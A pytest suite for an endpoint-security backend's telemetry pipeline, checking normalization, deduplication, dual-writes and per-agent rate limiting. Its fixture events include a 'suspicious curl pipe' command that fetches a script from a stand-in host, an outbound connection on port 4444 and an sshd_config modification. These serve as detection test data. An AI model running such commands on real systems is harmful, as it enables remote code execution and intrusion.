"""Phase 3 Tests: Normalized Telemetry Ingestion Pipeline, Deduplication, Dual-Write, Rate Limiting & Query APIs."""

import os
from pathlib import Path
import secrets
import sys

from fastapi.testclient import TestClient

BACKEND_DIR = Path(__file__).resolve().parents[1]
if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))

TEST_DB_PATH = BACKEND_DIR / "test_apt_sentinel.db"
os.environ.setdefault("DATABASE_URL", f"sqlite:///{TEST_DB_PATH.as_posix()}")
os.environ.setdefault("JWT_SECRET_KEY", "test_secret_key_for_pytest_suite_32bytes_min")
os.environ.setdefault("APP_ENV", "test")

from app.core.database import Base, SessionLocal, engine, ensure_schema_columns  # noqa: E402
from app.core.rate_limit import rate_limiter  # noqa: E402
from app.main import app  # noqa: E402
from app.models.entities import FileIntegrityEvent, NetworkEvent, Role, TelemetryRecord, User  # noqa: E402


def _setup_admin_and_endpoint(client: TestClient) -> tuple[dict[str, str], str, str]:
    rate_limiter._hits.clear()
    Base.metadata.create_all(bind=engine)
    ensure_schema_columns()
    suffix = secrets.token_hex(4)
    email = f"p3_admin_{suffix}@example.com"
    password = f"StrongPhase3!{suffix}"
    reg = client.post(
        "/api/auth/register",
        json={"username": f"p3_admin_{suffix}", "email": email, "full_name": "Phase3 Admin", "password": password},
    )
    assert reg.status_code in (200, 201), reg.text

    db = SessionLocal()
    try:
        user = db.query(User).filter(User.email == email).first()
        role = db.query(Role).filter(Role.name == "Security Administrator").first()
        if user and role:
            user.role_id = role.id
            db.commit()
    finally:
        db.close()

    login = client.post("/api/auth/login", json={"email": email, "password": password})
    assert login.status_code == 200
    tok = login.json().get("accessToken") or login.json().get("access_token")
    headers = {"Authorization": f"Bearer {tok}"}

    inv = client.post(
        "/api/endpoints/pre-register/invite",
        headers=headers,
        json={
            "hostname": f"phase3-ws-{suffix}",
            "target_ip": "10.40.2.25",
            "os_platform": "Linux",
            "department": "SOC",
            "ttl_minutes": 15,
        },
    )
    assert inv.status_code == 200, inv.text
    code = inv.json()["invite"]["inviteCode"]

    enr = client.post(
        "/api/endpoints/enroll",
        json={
            "enrollment_code": code,
            "device_name": f"Phase3 Sensor {suffix}",
            "hostname": f"phase3-ws-{suffix}",
            "os": "Linux",
            "os_version": "Ubuntu 24.04",
            "lan_ip": "10.40.2.25",
            "username": "secops",
            "user_consented": True,
        },
    )
    assert enr.status_code == 201, enr.text
    enr_uid = enr.json()["enrollment"]["enrollmentUid"]
    claim_secret = enr.json()["claim_secret"]

    approved = client.post(f"/api/endpoints/enrollment-requests/{enr_uid}/approve", headers=headers, json={})
    assert approved.status_code == 200, approved.text
    endpoint_id = approved.json()["endpointId"]

    claim = client.get(f"/api/endpoints/enroll/{enr_uid}/status", headers={"X-Claim-Secret": claim_secret})
    assert claim.status_code == 200, claim.text
    return headers, endpoint_id, claim.json()["agent_token"]


def test_phase3_normalization_deduplication_and_structured_storage() -> None:
    client = TestClient(app)
    headers, endpoint_id, agent_token = _setup_admin_and_endpoint(client)

    # 1. Heartbeat records normalized system_health TelemetryRecord
    hb = client.post(
        "/api/endpoints/heartbeat",
        headers={"X-Agent-Token": agent_token},
        json={
            "endpoint_id": endpoint_id,
            "hostname": "phase3-host",
            "lan_ip": "10.40.2.25",
            "cpu_usage": 21.5,
            "memory_usage": 48.0,
            "disk_usage": 39.2,
            "uptime_seconds": 9200.0,
            "connection_count": 7,
        },
    )
    assert hb.status_code == 200, hb.text
    tel_uid = hb.json()["telemetryUid"]
    assert tel_uid

    fixed_ts = "2026-12-06T17:30:00Z"
    batch = [
        {
            "event_id": f"ev_proc_{secrets.token_hex(4)}",
            "timestamp": fixed_ts,
            "event_type": "SUSPICIOUS_PROCESS",
            "category": "proc",  # alias -> process
            "severity": "high",
            "source": "Endpoint",
            "title": "Suspicious curl pipe",
            "description": "Curl execution inspected",
            "process_name": "curl",
            "process_id": 4421,
            "command_line": "curl -s https://example.invalid/x.sh",
            "mitre_technique": "T1059",
        },
        {
            "timestamp": fixed_ts,
            "event_type": "HIGH_RISK_PORT_CONNECTION",
            "category": "dns",  # alias -> network + dual-write NetworkEvent
            "severity": "high",
            "source": "Endpoint",
            "title": "Outbound 4444",
            "description": "Connection on port 4444",
            "source_ip": "10.40.2.25",
            "destination_ip": "198.51.100.88",
            "destination_port": 4444,
            "protocol": "tcp",
        },
        {
            "timestamp": fixed_ts,
            "event_type": "FILE_ACTIVITY",
            "category": "fim",  # alias -> file_integrity + dual-write FileIntegrityEvent
            "severity": "medium",
            "source": "Endpoint",
            "title": "FILE_MODIFIED: sshd_config",
            "description": "Watched file changed",
            "file_path": "/etc/ssh/sshd_config",
            "hash_before": "aaaa1111",
            "hash_after": "bbbb2222",
        },
        {
            "timestamp": fixed_ts,
            "event_type": "USB_DEVICE_CONNECTED",
            "category": "removable",  # alias -> usb
            "severity": "medium",
            "source": "Endpoint",
            "title": "USB Connected",
            "description": "Removable drive attached",
            "file_path": "/dev/sdb1",
            "raw_data": {"id": "sdb1", "name": "SanDisk Ultra", "mount": "/dev/sdb1", "fs": "vfat"},
        },
    ]

    first = client.post(
        "/api/telemetry/events",
        headers={"X-Agent-Token": agent_token},
        json={"endpoint_id": endpoint_id, "events": batch},
    )
    assert first.status_code == 200, first.text
    body1 = first.json()
    assert body1["ingested"] == 4
    assert body1["deduplicated"] == 0
    assert body1["normalizedCategories"] == {
        "process": 1,
        "network": 1,
        "file_integrity": 1,
        "usb": 1,
    }

    # 2. Retry exact same batch (offline reconnect replay) -> all 4 deduplicated cleanly!
    replay = client.post(
        "/api/telemetry/events",
        headers={"X-Agent-Token": agent_token},
        json={"endpoint_id": endpoint_id, "events": batch},
    )
    assert replay.status_code == 200, replay.text
    assert replay.json()["ingested"] == 0
    assert replay.json()["deduplicated"] == 4

    # 3. Verify structured TelemetryRecord + NetworkEvent + FileIntegrityEvent rows in DB
    db = SessionLocal()
    try:
        t_rows = db.query(TelemetryRecord).filter(TelemetryRecord.endpoint_uid == endpoint_id).all()
        cats = {r.category for r in t_rows}
        assert {"system_health", "process", "network", "file_integrity", "usb"}.issubset(cats)

        net_row = db.query(NetworkEvent).filter(NetworkEvent.dest_ip == "198.51.100.88").first()
        assert net_row is not None
        assert net_row.dest_port == 4444

        fim_row = db.query(FileIntegrityEvent).filter(FileIntegrityEvent.file_path == "/etc/ssh/sshd_config").first()
        assert fim_row is not None
        assert fim_row.change_type == "modified"
    finally:
        db.close()

    # 4. Query normalized telemetry & pipeline stats + endpoint USB/health slices
    q_usb = client.get(f"/api/telemetry/events?endpoint_id={endpoint_id}&category=usb", headers=headers)
    assert q_usb.status_code == 200, q_usb.text
    assert q_usb.json()["count"] == 1
    assert q_usb.json()["records"][0]["normalized"]["device_name"] == "SanDisk Ultra"

    stats = client.get(f"/api/telemetry/pipeline/stats?endpoint_id={endpoint_id}", headers=headers)
    assert stats.status_code == 200, stats.text
    s_body = stats.json()
    assert s_body["totalRecords"] == 5
    assert s_body["byCategory"]["system_health"] == 1
    assert s_body["byCategory"]["usb"] == 1

    ep_det = client.get(f"/api/endpoints/{endpoint_id}", headers=headers)
    assert ep_det.status_code == 200, ep_det.text
    recent = ep_det.json()["recent_activity"]
    assert len(recent["usb"]) == 1
    assert len(recent["health"]) == 1


def test_phase3_per_agent_rate_limit_isolation() -> None:
    client = TestClient(app)
    _, endpoint_id, agent_token = _setup_admin_and_endpoint(client)

    # Pre-fill agent rate limit bucket to 240/min for this specific endpoint_id
    for _ in range(240):
        rate_limiter.check(f"agent:{endpoint_id}:telemetry", 240)

    blocked = client.post(
        "/api/telemetry/events",
        headers={"X-Agent-Token": agent_token},
        json={
            "endpoint_id": endpoint_id,
            "events": [
                {
                    "event_type": "USB_DEVICE_CONNECTED",
                    "category": "usb",
                    "severity": "info",
                    "source": "Endpoint",
                    "title": "Rate limit check",
                    "description": "Should trigger per-agent 429",
                }
            ],
        },
    )
    assert blocked.status_code == 429
    rate_limiter._hits.clear()
